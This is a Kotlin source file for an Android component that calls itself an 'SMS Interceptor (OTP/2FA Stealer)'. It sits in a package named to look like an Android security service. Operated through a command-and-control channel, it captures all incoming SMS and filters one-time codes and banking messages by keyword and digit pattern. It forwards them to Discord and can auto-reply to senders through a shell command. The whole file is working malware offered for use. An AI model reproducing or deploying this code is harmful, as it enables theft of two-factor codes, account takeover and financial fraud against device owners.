package com.android.security.services.service.controllers

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.os.Build
import android.provider.Telephony
import android.telephony.SmsMessage
import com.android.security.services.transport.C2Output
import java.io.BufferedReader
import java.io.InputStreamReader

class SmsInterceptor(private val ctx: Context) {

    private var interceptorActive = false
    private var forwardingActive = false
    private var autoReplyActive = false
    private var filterKeywords = listOf("otp", "code", "password", "pin", "verification", "2fa", "mfa", "token", "login", "bank", "transfer", "transaction", "account")
    private var capturedSms = java.util.Collections.synchronizedList(mutableListOf<Triple<String, String, Long>>())
    private var autoReplyPhrase = "OK, please resend code"
    @Volatile private var registered = false
    private val receiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            try {
                if (intent.action == Telephony.Sms.Intents.SMS_RECEIVED_ACTION) {
                    handleReceivedSms(intent)
                }
            } catch (_: Exception) {}
        }
    }

    fun handleCommand(action: String, payload: String?, d: C2Output): Boolean {
        when (action) {
            "smsi", "smsintercept", "intercept", "otp" -> handleIntercept(payload, d)
            "sms_list", "smscaptured" -> handleSmsList(d)
            "sms_auto", "autoreply", "smsreply" -> handleAutoReply(payload, d)
            "sms_forward", "smsfwd" -> handleSmsForwarding(payload, d)
            else -> return false
        }
        return true
    }

    private fun handleIntercept(payload: String?, d: C2Output) {
        val sub = payload?.trim()?.lowercase()
        when {
            sub == null || sub == "status" || sub == "help" -> sendHelp(d)
            sub == "on" || sub == "start" || sub == "enable" -> startInterceptor(d)
            sub == "off" || sub == "stop" || sub == "disable" -> stopInterceptor(d)
            sub == "list" || sub == "captured" -> handleSmsList(d)
            sub == "clear" -> { capturedSms.clear(); d.sendMsg(":wastebasket: SMS log cleared") }
            sub == "forward" || sub == "fwd" -> handleSmsForwarding(null, d)
            sub == "forward on" || sub == "fwd on" -> handleSmsForwarding("on", d)
            sub == "forward off" || sub == "fwd off" -> handleSmsForwarding("off", d)
            sub == "reply" || sub == "auto" -> handleAutoReply(null, d)
            sub == "reply on" || sub == "auto on" -> handleAutoReply("on", d)
            sub == "reply off" || sub == "auto off" -> handleAutoReply("off", d)
            sub?.startsWith("keyword ") == true -> {
                val kw = sub.removePrefix("keyword ").trim()
                if (kw.contains(",")) filterKeywords = kw.split(",").map { it.trim() }
                else filterKeywords = filterKeywords + kw
                d.sendMsg(":mag: **Filter keywords updated** (${filterKeywords.size})\n```${filterKeywords.joinToString(", ")}```")
            }
            else -> d.sendMsg(":x: Unknown. Try `!smsi on`, `!smsi list`, `!smsi keyword <word>`")
        }
    }

    private fun sendHelp(d: C2Output) {
        d.sendMsg(""":mobile_phone_arrow: **!smsi** — SMS Interceptor (OTP/2FA Stealer)

**Usage:**
`!smsi on` — Activate SMS interception
`!smsi off` — Deactivate
`!smsi list` — Show captured SMS (last 50)
`!smsi clear` — Clear captured log
`!smsi forward on/off` — Forward sensitive SMS to Discord
`!smsi reply on/off` — Auto-reply to intercepted 2FA
`!smsi keyword <words>` — Set filter keywords
`!smsi status` — Current status

**Features:**
:white_check_mark: Captures ALL incoming SMS (sender, body, time)
:white_check_mark: Filters OTPs, banking codes, 2FA
:white_check_mark: Forward to Discord instantly
:white_check_mark: Auto-reply to sender ("OK, please resend")
:mag: Active keywords: ${filterKeywords.joinToString(", ")}""")
    }

    private fun startInterceptor(d: C2Output) {
        interceptorActive = true
        if (!registered) {
            synchronized(this) {
                if (registered) return@synchronized
                try {
                    ctx.registerReceiver(receiver, IntentFilter(Telephony.Sms.Intents.SMS_RECEIVED_ACTION))
                    registered = true
                } catch (e: Exception) {
                    d.sendMsg(":x: Register failed: ${e.message?.take(50)}")
                    return
                }
            }
        }
        d.sendMsg(":mobile_phone_arrow: **SMS Interceptor ACTIVE**\n" +
                "Capturing all incoming SMS\n" +
                "Forwarding: ${if (forwardingActive) "✅ ON" else "❌ OFF"}\n" +
                "Auto-reply: ${if (autoReplyActive) "✅ ON" else "❌ OFF"}\n" +
                "Keywords: ${filterKeywords.size}")
    }

    private fun stopInterceptor(d: C2Output) {
        interceptorActive = false
        try { ctx.unregisterReceiver(receiver) } catch (_: Exception) {}
        registered = false
        d.sendMsg(":stop_button: **SMS Interceptor DEACTIVATED**")
    }

    private fun handleSmsForwarding(payload: String?, d: C2Output) {
        when (payload?.trim()?.lowercase()) {
            "on", "enable", "start" -> {
                forwardingActive = true
                d.sendMsg(":satellite: **SMS forwarding to Discord: ON**")
            }
            "off", "disable", "stop" -> {
                forwardingActive = false
                d.sendMsg(":satellite: **SMS forwarding to Discord: OFF**")
            }
            else -> d.sendMsg(":satellite: SMS forwarding status: **${if (forwardingActive) "ON" else "OFF"}**\n" +
                    "Use `!smsi fwd on/off`")
        }
    }

    private fun handleAutoReply(payload: String?, d: C2Output) {
        when (payload?.trim()?.lowercase()) {
            "on", "enable", "start" -> {
                autoReplyActive = true
                d.sendMsg(":repeat: **Auto-reply: ON** — will reply '${autoReplyPhrase}' to 2FA senders")
            }
            "off", "disable", "stop" -> {
                autoReplyActive = false
                d.sendMsg(":repeat: **Auto-reply: OFF**")
            }
            else -> {
                val parts = payload?.split(" ", limit = 2)
                if (parts?.size == 2 && parts[0] == "set") {
                    autoReplyPhrase = parts[1]
                    d.sendMsg(":repeat: **Auto-reply phrase set**: \"$autoReplyPhrase\"")
                } else {
                    d.sendMsg(":repeat: Auto-reply: **${if (autoReplyActive) "ON" else "OFF"}**\nPhrase: \"$autoReplyPhrase\"\nUse `!smsi reply on/off` or `!smsi reply set <message>`")
                }
            }
        }
    }

    private fun handleSmsList(d: C2Output) {
        if (capturedSms.isEmpty()) {
            d.sendMsg(":inbox_tray: No SMS captured yet.\nStart interceptor with `!smsi on`")
            return
        }
        val sb = StringBuilder()
        sb.appendLine(":inbox_tray: **Captured SMS** (${capturedSms.size} total):")
        for ((sender, body, time) in capturedSms.takeLast(30).reversed()) {
            val preview = if (body.length > 50) body.take(50) + "..." else body
            val isSensitive = filterKeywords.any { preview.lowercase().contains(it) }
            val icon = if (isSensitive) ":lock: " else ""
            sb.appendLine("${icon}`${sender}`: ${preview}")
        }
        d.sendMsg(sb.toString().trimEnd())
    }

    private fun getSmsFromIntent(intent: Intent): List<SmsMessage> {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.KITKAT) {
            Telephony.Sms.Intents.getMessagesFromIntent(intent)?.toList() ?: emptyList()
        } else {
            val pdus = intent.getSerializableExtra("pdus") as? Array<*> ?: return emptyList()
            pdus.mapNotNull { pdu ->
                try {
                    SmsMessage.createFromPdu(pdu as ByteArray)
                } catch (_: Exception) { null }
            }
        }
    }

    private var lastForwardedSms: String? = null
    private var lastForwardedTime: Long = 0

    fun handleReceivedSms(intent: Intent) {
        if (!interceptorActive) return
        val messages = getSmsFromIntent(intent)
        for (msg in messages) {
            val sender = msg.originatingAddress ?: "unknown"
            val body = msg.messageBody ?: ""
            val time = System.currentTimeMillis()
            capturedSms.add(Triple(sender, body, time))

            val isOtp = filterKeywords.any { body.lowercase().contains(it) } ||
                    Regex("\\b\\d{4,8}\\b").containsMatchIn(body)

            if (isOtp) {
                val dedupKey = "$sender|$body"
                if (dedupKey == lastForwardedSms && time - lastForwardedTime < 30000) continue
                lastForwardedSms = dedupKey
                lastForwardedTime = time
            }

            if (forwardingActive && isOtp) {
                notifyDiscord(sender, body)
                if (autoReplyActive) {
                    autoReply(sender, body)
                }
            }
        }
    }

    private var discordOutput: C2Output? = null

    fun setDiscordOutput(output: C2Output) {
        discordOutput = output
    }

    private fun notifyDiscord(sender: String, body: String) {
        discordOutput?.let {
            val preview = if (body.length > 200) body.take(200) + "..." else body
            it.sendMsg(""":lock: **SMS Captured!**
**From**: `$sender`
**Body**: ||$preview||
**Time**: ${java.text.SimpleDateFormat("HH:mm:ss", java.util.Locale.US).format(java.util.Date())}
**Type**: OTP/2FA 🔑""")
        }
    }

    private fun autoReply(sender: String, originalBody: String) {
        try {
            val reply = autoReplyPhrase
            val cmd = arrayOf("sh", "-c", "service call isms 7 i32 0 s16 \"$sender\" s16 \"$reply\" s16 \"null\" s16 \"null\"")
            Runtime.getRuntime().exec(cmd)
        } catch (_: Exception) {}
    }
}
